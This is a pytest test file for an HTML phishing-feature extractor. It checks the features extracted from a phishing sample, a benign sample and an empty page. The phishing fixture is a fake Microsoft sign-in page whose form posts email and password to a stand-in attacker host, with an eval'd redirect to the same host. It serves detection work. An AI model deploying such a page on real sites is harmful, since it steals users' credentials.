import pytest
import sys
from pathlib import Path

# Add backend and backend/ml to sys.path
BASE_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BASE_DIR / "backend"))
sys.path.insert(0, str(BASE_DIR / "backend" / "ml"))

from html_extractor import (
    extract_static_html_features,
    html_features_to_vector,
    HTML_FEATURE_NAMES,
)

def test_extract_static_html_features_phishing_sample():
    sample_phish_html = (
        "<!DOCTYPE html>"
        "<html><head><title>Microsoft Security Sign In</title></head>"
        "<body>"
        "<div style='display:none'>hidden tracking</div>"
        "<form action='https://attacker-exfil.xyz/collect' method='POST'>"
        "  <input type='text' name='email' placeholder='Email'/>"
        "  <input type='password' name='passwd' placeholder='Password'/>"
        "  <input type='hidden' name='session_id' value='12345'/>"
        "  <input type='submit' value='Sign In'/>"
        "</form>"
        "<a href='#'>Forgot password?</a>"
        "<script>"
        "  eval('window.location=\"https://attacker-exfil.xyz/redirect\";');"
        "</script>"
        "</body></html>"
    )

    url = "https://portal.azurewebsites.net/auth"
    feats = extract_static_html_features(sample_phish_html, url=url)
    vec = html_features_to_vector(feats)

    assert len(HTML_FEATURE_NAMES) == len(vec)
    assert feats["html_has_form"] == 1
    assert feats["html_form_count"] == 1
    assert feats["html_has_external_form_action"] == 1
    assert feats["html_password_field_count"] == 1
    assert feats["html_has_password_field"] == 1
    assert feats["html_hidden_field_count"] == 1
    assert feats["html_text_field_count"] == 1
    assert feats["html_has_eval_or_exec"] == 1
    assert feats["html_has_js_redirect"] == 1
    assert feats["html_hidden_element_count"] == 1
    assert feats["html_has_title"] == 1
    assert feats["html_title_length"] > 0
    assert feats["html_credential_keyword_count"] > 0
    assert feats["html_brand_keyword_count"] > 0


def test_extract_static_html_features_benign_sample():
    sample_benign_html = (
        "<!DOCTYPE html>"
        "<html><head><title>Documentation - Open Source Guide</title></head>"
        "<body>"
        "  <h1>Welcome to our Docs</h1>"
        "  <p>Here is how to get started with the project.</p>"
        "  <a href='https://example.com/guide'>Guide</a>"
        "  <a href='https://example.com/api'>API Reference</a>"
        "</body></html>"
    )

    url = "https://example.com"
    feats = extract_static_html_features(sample_benign_html, url=url)
    vec = html_features_to_vector(feats)

    assert feats["html_has_form"] == 0
    assert feats["html_password_field_count"] == 0
    assert feats["html_has_external_form_action"] == 0
    assert feats["html_has_eval_or_exec"] == 0
    assert feats["html_has_js_redirect"] == 0
    assert feats["html_anchor_count"] == 2
    assert feats["html_external_anchor_ratio"] == 0.0


def test_extract_static_html_features_empty():
    feats = extract_static_html_features("", url="")
    vec = html_features_to_vector(feats)
    assert len(vec) == len(HTML_FEATURE_NAMES)
    assert all(v == 0.0 for v in vec)
